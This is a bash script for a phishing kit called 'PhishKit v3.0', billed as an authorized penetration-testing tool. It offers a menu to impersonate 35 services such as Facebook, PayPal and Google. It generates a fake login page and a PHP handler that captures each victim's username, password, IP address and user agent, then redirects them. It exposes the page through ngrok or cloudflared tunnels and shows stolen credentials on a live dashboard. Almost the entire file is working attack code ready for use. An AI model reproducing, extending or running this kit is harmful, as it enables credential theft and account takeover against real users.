#!/bin/bash

##   PhishKit v3.0 — Live Dashboard Edition
##   Authorized Penetration Testing Tool
##   Custom UI by inshad ameer (insta: _ameer_734)

R='\033[1;91m'; G='\033[1;92m'; Y='\033[1;93m'
B='\033[1;94m'; C='\033[1;96m'; W='\033[1;97m'; N='\033[0m'

BASE="$PWD"; WEB="$BASE/sites"; LOGS="$BASE/logs"; PORT="8080"
PHP_PID=""; NGROK_PID=""; CFD_PID=""

cleanup() {
    kill $PHP_PID $NGROK_PID $CFD_PID 2>/dev/null
    echo -e "\n${R}[!] Server stopped${N}"
    exit 0
}
trap cleanup SIGINT SIGTERM

check_deps() {
    for dep in php curl wget; do
        if ! command -v $dep &>/dev/null; then
            echo -e "${Y}[+] Installing $dep...${N}"
            sudo apt install $dep -y &>/dev/null
        fi
    done
}

## Banner
banner() {
    clear
    echo -e "${R}╔══════════════════════════════════════╗${N}"
    echo -e "${R}║${N}         ${C}🎣  PhishKit v3.0${N}              ${R}║${N}"
    echo -e "${R}║${N}    ${Y}Authorized Penetration Test Tool${N}    ${R}║${N}"
    echo -e "${R}╚══════════════════════════════════════╝${N}"
    echo
    echo -e "${R}[-]${N} Tool Created by inshad ameer (insta: ${C}_ameer_734${N})"
    echo
}

## Template Selection
main_menu() {
    banner
    echo -e "${R}[${W}::${R}]${Y} Select An Attack For Your Victim ${R}[${W}::${R}]${Y}"
    echo
    echo -e "${R}[${W}01${R}]${C} Facebook      ${R}[${W}11${R}]${C} Twitch       ${R}[${W}21${R}]${C} DeviantArt"
    echo -e "${R}[${W}02${R}]${C} Instagram     ${R}[${W}12${R}]${C} Pinterest    ${R}[${W}22${R}]${C} Badoo"
    echo -e "${R}[${W}03${R}]${C} Google        ${R}[${W}13${R}]${C} Snapchat     ${R}[${W}23${R}]${C} Origin"
    echo -e "${R}[${W}04${R}]${C} Microsoft     ${R}[${W}14${R}]${C} Linkedin     ${R}[${W}24${R}]${C} DropBox"
    echo -e "${R}[${W}05${R}]${C} Netflix       ${R}[${W}15${R}]${C} Ebay         ${R}[${W}25${R}]${C} Yahoo"
    echo -e "${R}[${W}06${R}]${C} Paypal        ${R}[${W}16${R}]${C} Quora        ${R}[${W}26${R}]${C} Wordpress"
    echo -e "${R}[${W}07${R}]${C} Steam         ${R}[${W}17${R}]${C} Protonmail   ${R}[${W}27${R}]${C} Yandex"
    echo -e "${R}[${W}08${R}]${C} Twitter       ${R}[${W}18${R}]${C} Spotify      ${R}[${W}28${R}]${C} StackoverFlow"
    echo -e "${R}[${W}09${R}]${C} Playstation   ${R}[${W}19${R}]${C} Reddit       ${R}[${W}29${R}]${C} Vk"
    echo -e "${R}[${W}10${R}]${C} Tiktok        ${R}[${W}20${R}]${C} Adobe        ${R}[${W}30${R}]${C} XBOX"
    echo -e "${R}[${W}31${R}]${C} Mediafire     ${R}[${W}32${R}]${C} Gitlab       ${R}[${W}33${R}]${C} Github"
    echo -e "${R}[${W}34${R}]${C} Discord       ${R}[${W}35${R}]${C} Roblox"
    echo
    echo -e "                                     ${R}[${W}99${R}]${C} About         ${R}[${W}00${R}]${C} Exit"
    echo
    echo -ne "${R}[-]${N} Select an option : "
    read choice

    case $choice in
        1|01) TEMPLATE="facebook" ;;
        2|02) TEMPLATE="instagram" ;;
        3|03) TEMPLATE="google" ;;
        4|04) TEMPLATE="microsoft" ;;
        5|05) TEMPLATE="netflix" ;;
        6|06) TEMPLATE="paypal" ;;
        7|07) TEMPLATE="steam" ;;
        8|08) TEMPLATE="twitter" ;;
        9|09) TEMPLATE="playstation" ;;
        10) TEMPLATE="tiktok" ;;
        11) TEMPLATE="twitch" ;;
        12) TEMPLATE="pinterest" ;;
        13) TEMPLATE="snapchat" ;;
        14) TEMPLATE="linkedin" ;;
        15) TEMPLATE="ebay" ;;
        16) TEMPLATE="quora" ;;
        17) TEMPLATE="protonmail" ;;
        18) TEMPLATE="spotify" ;;
        19) TEMPLATE="reddit" ;;
        20) TEMPLATE="adobe" ;;
        21) TEMPLATE="deviantart" ;;
        22) TEMPLATE="badoo" ;;
        23) TEMPLATE="origin" ;;
        24) TEMPLATE="dropbox" ;;
        25) TEMPLATE="yahoo" ;;
        26) TEMPLATE="wordpress" ;;
        27) TEMPLATE="yandex" ;;
        28) TEMPLATE="stackoverflow" ;;
        29) TEMPLATE="vk" ;;
        30) TEMPLATE="xbox" ;;
        31) TEMPLATE="mediafire" ;;
        32) TEMPLATE="gitlab" ;;
        33) TEMPLATE="github" ;;
        34) TEMPLATE="discord" ;;
        35) TEMPLATE="roblox" ;;
        99)
            banner
            echo -e "${C}PhishKit v3.0${N} - Authorized Penetration Testing Tool"
            echo -e "${C}Live Dashboard • IP Tracking • Credential Capture${N}"
            echo -e "${C}Created by inshad ameer${N}"
            echo
            echo -ne "${R}[-]${N} Press enter to return... "; read
            main_menu
            return
            ;;
        0|00) echo -e "${R}[!] Exiting...${N}"; exit 0 ;;
        *)
            echo -ne "\n${R}[${W}!${R}]${R} Invalid Option...${N}"; sleep 1; main_menu
            return
            ;;
    esac
    get_redirect
}

## Redirect URL
get_redirect() {
    banner
    echo -e "${R}[${W}::${R}]${Y} Enter Custom Redirect URL ${R}[${W}::${R}]${Y}"
    echo
    echo -e "${C}Victim will be redirected here after submitting credentials.${N}"
    echo
    echo -ne "${R}[-]${N} Redirect URL : "
    read REDIRECT_URL
    [[ -z "$REDIRECT_URL" ]] && REDIRECT_URL="https://google.com"
    echo -e "${G}[+] Redirect set to: ${C}$REDIRECT_URL${N}"
    sleep 1
    select_hosting
}

## Hosting Method
select_hosting() {
    banner
    echo -e "${R}[${W}::${R}]${Y} Select Hosting Method ${R}[${W}::${R}]${Y}"
    echo
    echo -e "${R}[${W}01${R}]${C} Localhost (PHP built-in server)"
    echo -e "${R}[${W}02${R}]${C} ngrok tunnel"
    echo -e "${R}[${W}03${R}]${C} Cloudflared tunnel"
    echo
    echo -ne "${R}[-]${N} Select an option : "
    read host

    case $host in
        1|01) HOST="local" ;;
        2|02) HOST="ngrok" ;;
        3|03) HOST="cloudflared" ;;
        *) echo -ne "\n${R}[${W}!${R}]${R} Invalid Option...${N}"; sleep 1; select_hosting; return ;;
    esac
    build_template
}

## Build Template with IP logging & credential capture
build_template() {
    mkdir -p "$WEB/$TEMPLATE"

    cat > "$WEB/$TEMPLATE/index.html" << 'HTMLEOF'
<!DOCTYPE html>
<html>
<head>
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Sign In</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,sans-serif;background:#f0f2f5;display:flex;justify-content:center;align-items:center;height:100vh}
.box{background:#fff;border-radius:12px;box-shadow:0 2px 12px rgba(0,0,0,0.08);padding:32px;width:380px;max-width:90vw;text-align:center}
.logo{font-size:28px;font-weight:700;margin-bottom:24px;color:#1a1a1a}
input{width:100%;padding:12px 14px;margin:6px 0;border:1px solid #ddd;border-radius:8px;font-size:15px;outline:none}
input:focus{border-color:#1877f2;box-shadow:0 0 0 2px rgba(24,119,242,0.15)}
button{width:100%;padding:12px;background:#1877f2;color:#fff;border:none;border-radius:8px;font-size:16px;font-weight:600;cursor:pointer;margin-top:12px}
button:hover{background:#166fe5}
.footer{margin-top:16px;font-size:13px;color:#666}
</style>
</head>
<body>
<div class="box">
<div class="logo">SIGN IN</div>
<form action="login.php" method="POST">
<input type="text" name="username" placeholder="Username or Email" required autofocus><br>
<input type="password" name="password" placeholder="Password" required><br>
<button type="submit">Log In</button>
</form>
<div class="footer">Secure login • Protected</div>
</div>
</body>
</html>
HTMLEOF

    sed -i "s/SIGN IN/${TEMPLATE^} Login/" "$WEB/$TEMPLATE/index.html"

    cat > "$WEB/$TEMPLATE/login.php" << PHPLOF
<?php
\$ts = date("Y-m-d H:i:s");
\$ip = \$_SERVER['REMOTE_ADDR'];
\$ua = \$_SERVER['HTTP_USER_AGENT'];

// Log the visit (IP captured)
\$visit_log = "[VISIT] \$ts | IP: \$ip | UA: \$ua\n";
file_put_contents("$LOGS/$TEMPLATE.log", \$visit_log, FILE_APPEND | LOCK_EX);

// Also write to a live feed file for the dashboard
file_put_contents("$LOGS/${TEMPLATE}_live.txt", "VISIT:\$ts:\$ip\n", FILE_APPEND | LOCK_EX);

// If this is a form submission (POST), capture credentials
if (\$_SERVER['REQUEST_METHOD'] === 'POST') {
    \$data = "=== CREDENTIALS CAPTURED ===\n";
    \$data .= "Time: \$ts\nIP: \$ip\n";
    foreach(\$_POST as \$k => \$v) {
        \$data .= ucfirst(\$k) . ": \$v\n";
    }
    \$data .= "User-Agent: \$ua\n";
    \$data .= "==========================\n\n";

    file_put_contents("$LOGS/$TEMPLATE.log", \$data, FILE_APPEND | LOCK_EX);

    // Write credentials to live feed
    \$cred_line = "CRED:\$ts:\$ip:";
    foreach(\$_POST as \$k => \$v) {
        \$cred_line .= "\$k=\$v|";
    }
    \$cred_line .= "\n";
    file_put_contents("$LOGS/${TEMPLATE}_live.txt", \$cred_line, FILE_APPEND | LOCK_EX);

    // Redirect victim
    header("Location: $REDIRECT_URL");
    exit;
}
?>
PHPLOF

    mkdir -p "$LOGS"
    > "$LOGS/${TEMPLATE}_live.txt"
    launch
}

## Live Dashboard
dashboard() {
    local visit_count=0
    local cred_count=0

    while true; do
        clear
        echo -e "${R}╔══════════════════════════════════════════════════════╗${N}"
        echo -e "${R}║${N}              ${W}PHISHKIT LIVE DASHBOARD${N}                ${R}║${N}"
        echo -e "${R}╠══════════════════════════════════════════════════════╣${N}"
        echo -e "${R}║${N}  ${C}URL:     ${W}$URL${N}  ${R}║${N}"
        echo -e "${R}║${N}  ${C}Template:${W} $TEMPLATE${N}                               ${R}║${N}"
        echo -e "${R}║${N}  ${C}Redirect:${W} $REDIRECT_URL${N}                    ${R}║${N}"
        echo -e "${R}║${N}  ${C}Log File:${W} $LOGS/$TEMPLATE.log${N}         ${R}║${N}"
        echo -e "${R}╠══════════════════════════════════════════════════════╣${N}"

        # Show localhost public hosting tip
        if [[ "$HOST" == "local" ]]; then
            echo -e "${R}║${N}  ${Y}[!] To host publicly, open a 2nd terminal and run:${N}  ${R}║${N}"
            echo -e "${R}║${N}  ${G}cloudflared tunnel --url http://127.0.0.1:$PORT${N}   ${R}║${N}"
            echo -e "${R}╠══════════════════════════════════════════════════════╣${N}"
        fi

        # Read live feed for new events
        if [[ -f "$LOGS/${TEMPLATE}_live.txt" ]]; then
            while IFS= read -r line; do
                if [[ "$line" == VISIT:* ]]; then
                    ((visit_count++))
                    IFS=':' read -r _ ts ip <<< "$line"
                    echo -e "${R}║${N}  ${Y}[VISIT]${N} ${G}$ts${N} | IP: ${C}$ip${N}                ${R}║${N}"
                elif [[ "$line" == CRED:* ]]; then
                    ((cred_count++))
                    IFS=':' read -r _ ts ip creds <<< "$line"
                    echo -e "${R}║${N}  ${R}[CRED]${N} ${G}$ts${N} | IP: ${C}$ip${N}               ${R}║${N}"
                    # Parse individual fields
                    IFS='|' read -ra fields <<< "$creds"
                    for field in "${fields[@]}"; do
                        [[ -z "$field" ]] && continue
                        key="${field%%=*}"
                        val="${field#*=}"
                        echo -e "${R}║${N}         ${W}$key${N}: ${G}$val${N}                         ${R}║${N}"
                    done
                    echo -e "${R}║${N}  ${R}────────────────────────────────────────────${N}  ${R}║${N}"
                fi
            done < "$LOGS/${TEMPLATE}_live.txt"
        fi

        echo -e "${R}╠══════════════════════════════════════════════════════╣${N}"
        echo -e "${R}║${N}  ${W}Total Visits:${N} ${C}$visit_count${N}    ${W}Credentials Captured:${N} ${R}$cred_count${N}          ${R}║${N}"
        echo -e "${R}╚══════════════════════════════════════════════════════╝${N}"
        echo
        echo -e "${Y}Press Ctrl+C to stop server and return to menu${N}"

        sleep 2
    done
}

## Launch Server
launch() {
    cd "$WEB/$TEMPLATE"

    php -S 0.0.0.0:$PORT &>/dev/null &
    PHP_PID=$!
    sleep 1

    case $HOST in
        local)
            URL="http://localhost:$PORT"
            ;;
        ngrok)
            command -v ngrok &>/dev/null || {
                echo -e "${Y}[+] Installing ngrok...${N}"
                wget -q https://bin.equinox.io/c/bNyj1mQVY4c/ngrok-v3-stable-linux-amd64.tgz
                tar xzf ngrok-v3-stable-linux-amd64.tgz; sudo mv ngrok /usr/local/bin/
            }
            echo -e "${Y}[*] Starting ngrok tunnel...${N}"
            ngrok http $PORT --log=stdout &>/dev/null & NGROK_PID=$!
            sleep 3
            URL=$(curl -s http://127.0.0.1:4040/api/tunnels | grep -o '"public_url":"https://[^"]*' | head -1 | cut -d'"' -f4)
            ;;
        cloudflared)
            command -v cloudflared &>/dev/null || {
                echo -e "${Y}[+] Installing cloudflared...${N}"
                wget -q https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-amd64 -O /tmp/cloudflared
                chmod +x /tmp/cloudflared; sudo mv /tmp/cloudflared /usr/local/bin/
            }
            echo -e "${Y}[*] Starting Cloudflared tunnel...${N}"
            cloudflared tunnel --url http://localhost:$PORT &>/tmp/cfd.log & CFD_PID=$!
            sleep 4
            URL=$(grep -o 'https://[a-z0-9]*\.trycloudflare\.com' /tmp/cfd.log | head -1)
            ;;
    esac

    ## Show info then launch dashboard
    banner
    echo -e "${R}[${W}::${R}]${G} Server is LIVE!${N}"
    echo
    echo -e "${R}[${W}+${R}]${C} Phishing URL : ${W}$URL"
    echo -e "${R}[${W}+${R}]${C} Template     : ${W}$TEMPLATE"
    echo -e "${R}[${W}+${R}]${C} Redirect     : ${W}$REDIRECT_URL"
    echo -e "${R}[${W}+${R}]${C} Logs         : ${W}$LOGS/$TEMPLATE.log"
    echo
    echo -e "${Y}Launching live dashboard in 3 seconds...${N}"
    sleep 3

    dashboard
}

## Start
check_deps
main_menu
